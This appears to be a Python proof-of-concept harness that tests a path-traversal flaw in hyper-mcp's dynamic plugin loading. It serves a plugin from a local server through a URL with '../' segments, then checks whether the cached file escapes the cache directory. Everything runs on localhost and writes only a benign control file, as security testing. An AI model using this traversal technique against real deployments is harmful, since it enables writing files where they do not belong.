import json, subprocess, threading, http.server, socketserver, os, glob, hashlib
ROOT="/tmp/opencode/hmcp-poc"
HOME=f"{ROOT}/home"
BIN=os.environ.get("HMCP_BIN", os.path.expanduser("~/Repos/hyper-mcp/target/release/hyper-mcp"))
HITS=[]
os.makedirs(ROOT, exist_ok=True)
os.makedirs(HOME, exist_ok=True)
ENV=dict(os.environ, HOME=HOME)
ENV["XDG_CACHE_HOME"]=f"{HOME}/.cache"
CONFIG=f"{ROOT}/config.json"
if not os.path.exists(CONFIG):
    with open(CONFIG, "w") as f: json.dump({"dynamic_loading": True, "plugins": {}}, f)
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        HITS.append(self.path); body=b"NEG_CONTROL_BODY"
        self.send_response(200); self.send_header("Content-Length",str(len(body))); self.end_headers(); self.wfile.write(body)
    def log_message(self,*a): pass
srv=socketserver.TCPServer(("127.0.0.1",0),H); port=srv.server_address[1]
threading.Thread(target=srv.serve_forever,daemon=True).start()
target=f"{ROOT}/NEG.txt"
if os.path.exists(target): os.unlink(target)
url=f"http://127.0.0.1:{port}/../../../../tmp/opencode/hmcp-poc/NEG.txt"
p=subprocess.Popen([BIN,"--config-file",CONFIG],stdin=subprocess.PIPE,stdout=subprocess.PIPE,stderr=subprocess.PIPE,text=True,bufsize=1,env=ENV)
def send(o): p.stdin.write(json.dumps(o)+"\n"); p.stdin.flush()
def read_until(i):
    while True:
        l=p.stdout.readline()
        if not l: return None
        try: m=json.loads(l)
        except: continue
        if m.get("id")==i: return m
send({"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"neg","version":"0"}}})
read_until(1); send({"jsonrpc":"2.0","method":"notifications/initialized"})
send({"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"hyper_mcp-load_plugin","arguments":{"name":"neg","config":{"url":url}}}})
res=read_until(2); p.stdin.close(); p.wait(timeout=20)
cache=f"{HOME}/.cache/hyper-mcp"
print("URL:",url); print("POC_HOME:",HOME); print("XDG_CACHE_HOME:",ENV["XDG_CACHE_HOME"]); print("CACHE_ROOT:",cache); print("SERVER_HITS:",HITS)
print("TOOL_IS_ERROR:", (res or {}).get("result",{}).get("isError"))
print("ESCAPED_TARGET_EXISTS:",os.path.exists(target))
found=[x for x in glob.glob(cache+"/**/NEG.txt",recursive=True)]
print("CACHE_PATH_FOUND:",found)
for f in found: print("CACHE_SHA256:",hashlib.sha256(open(f,'rb').read()).hexdigest())
